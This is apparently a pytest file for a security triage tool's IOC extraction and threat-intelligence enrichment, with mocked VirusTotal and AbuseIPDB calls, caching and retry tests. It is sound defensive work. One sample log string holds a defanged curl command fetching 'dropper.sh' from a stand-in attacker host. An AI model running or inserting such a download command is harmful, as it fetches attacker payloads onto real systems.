"""Tests for Phase 6 IOC extraction, mocked enrichment, caching, and asset context."""

from __future__ import annotations

from datetime import datetime, timezone
from pathlib import Path
from typing import Any
from unittest.mock import MagicMock

import requests

from triage.dedup import Incident
from triage.enrich import (
    EnrichmentCache,
    enrich_incident,
    extract_iocs,
    load_assets,
)


def _make_incident(
    src_ip: str | None = "45.33.32.156",
    agent_name: str = "victim-ubuntu",
    sample_full_log: str = "",
) -> Incident:
    now = datetime(2026, 12, 3, 9, 0, 0, tzinfo=timezone.utc)
    return Incident(
        incident_id="inc-enrich-test",
        dedup_key=("5710", agent_name, src_ip),
        rule_id="5710",
        agent_name=agent_name,
        src_ip=src_ip,
        alert_ids=["a-1"],
        count=1,
        first_seen=now,
        last_seen=now,
        highest_rule_level=5,
        iocs=[src_ip] if src_ip else [],
        sample_full_log=sample_full_log,
    )


def _mock_response(status_code: int, payload: dict[str, Any] | None = None) -> MagicMock:
    resp = MagicMock(spec=requests.Response)
    resp.status_code = status_code
    resp.json.return_value = payload or {}
    return resp


def test_extract_iocs_refangs_and_skips_private_ips() -> None:
    inc = _make_incident(
        src_ip="192.168.56.30",
        sample_full_log=(
            "curl hxxp://evil[.]example[.]com/dropper.sh from 10.0.0.5 "
            "callback 8.8.8.8 sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        ),
    )
    iocs = extract_iocs(inc)
    assert iocs.ips == ["8.8.8.8"]
    assert "http://evil.example.com/dropper.sh" in iocs.urls
    assert "evil.example.com" in iocs.domains
    assert "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855" in iocs.hashes


def test_enrich_malicious_ip_and_uses_cache(tmp_path: Path) -> None:
    assets = load_assets(Path("config/assets.yaml"))
    cache = EnrichmentCache(tmp_path / "cache.sqlite")
    session = MagicMock(spec=requests.Session)
    session.get.side_effect = [
        _mock_response(200, {"data": {"attributes": {"last_analysis_stats": {"malicious": 9}}}}),
        _mock_response(200, {"data": {"abuseConfidenceScore": 88}}),
    ]

    inc = _make_incident(src_ip="45.33.32.156", agent_name="victim-ubuntu")
    res1 = enrich_incident(
        inc, assets, cache=cache, session=session, vt_api_key="vt", abuse_api_key="ab"
    )
    assert res1.status == "ok"
    assert res1.asset_criticality == "critical"
    assert res1.max_vt_malicious == 9
    assert res1.max_abuse_score == 88
    assert session.get.call_count == 2

    # Second run must hit SQLite cache and make zero HTTP calls
    res2 = enrich_incident(
        inc, assets, cache=cache, session=session, vt_api_key="vt", abuse_api_key="ab"
    )
    assert res2.max_vt_malicious == 9
    assert res2.max_abuse_score == 88
    assert session.get.call_count == 2


def test_enrich_clean_ip(tmp_path: Path) -> None:
    assets = load_assets(Path("config/assets.yaml"))
    cache = EnrichmentCache(tmp_path / "cache.sqlite")
    session = MagicMock(spec=requests.Session)
    session.get.side_effect = [
        _mock_response(200, {"data": {"attributes": {"last_analysis_stats": {"malicious": 0}}}}),
        _mock_response(200, {"data": {"abuseConfidenceScore": 0}}),
    ]

    res = enrich_incident(
        _make_incident(src_ip="1.1.1.1", agent_name="wazuh"),
        assets,
        cache=cache,
        session=session,
        vt_api_key="vt",
        abuse_api_key="ab",
    )
    assert res.status == "ok"
    assert res.asset_criticality == "medium"
    assert res.max_vt_malicious == 0
    assert res.max_abuse_score == 0


def test_enrich_timeout_returns_unavailable_never_clean(tmp_path: Path) -> None:
    assets = load_assets(Path("config/assets.yaml"))
    cache = EnrichmentCache(tmp_path / "cache.sqlite")
    session = MagicMock(spec=requests.Session)
    session.get.side_effect = requests.Timeout("timed out")

    res = enrich_incident(
        _make_incident(src_ip="8.8.4.4"),
        assets,
        cache=cache,
        session=session,
        vt_api_key="vt",
        abuse_api_key="ab",
    )
    assert res.status == "unavailable"
    assert res.ip_results[0].status == "unavailable"
    assert res.ip_results[0].vt_malicious is None
    assert res.ip_results[0].abuse_score is None
    assert res.ip_results[0].errors


def test_enrich_retries_on_429_and_recovers(tmp_path: Path) -> None:
    assets = load_assets(Path("config/assets.yaml"))
    cache = EnrichmentCache(tmp_path / "cache.sqlite")
    session = MagicMock(spec=requests.Session)
    sleeps: list[float] = []
    session.get.side_effect = [
        _mock_response(429),
        _mock_response(200, {"data": {"attributes": {"last_analysis_stats": {"malicious": 3}}}}),
        _mock_response(200, {"data": {"abuseConfidenceScore": 40}}),
    ]

    res = enrich_incident(
        _make_incident(src_ip="9.9.9.9"),
        assets,
        cache=cache,
        session=session,
        vt_api_key="vt",
        abuse_api_key="ab",
        sleep_fn=sleeps.append,
    )
    assert res.status == "ok"
    assert res.max_vt_malicious == 3
    assert res.max_abuse_score == 40
    assert sleeps == [2.0]


def test_private_only_ip_marks_no_public_iocs() -> None:
    assets = load_assets(Path("config/assets.yaml"))
    res = enrich_incident(_make_incident(src_ip="192.168.56.30"), assets)
    assert res.status == "no_public_iocs"
    assert res.extracted_iocs.ips == []
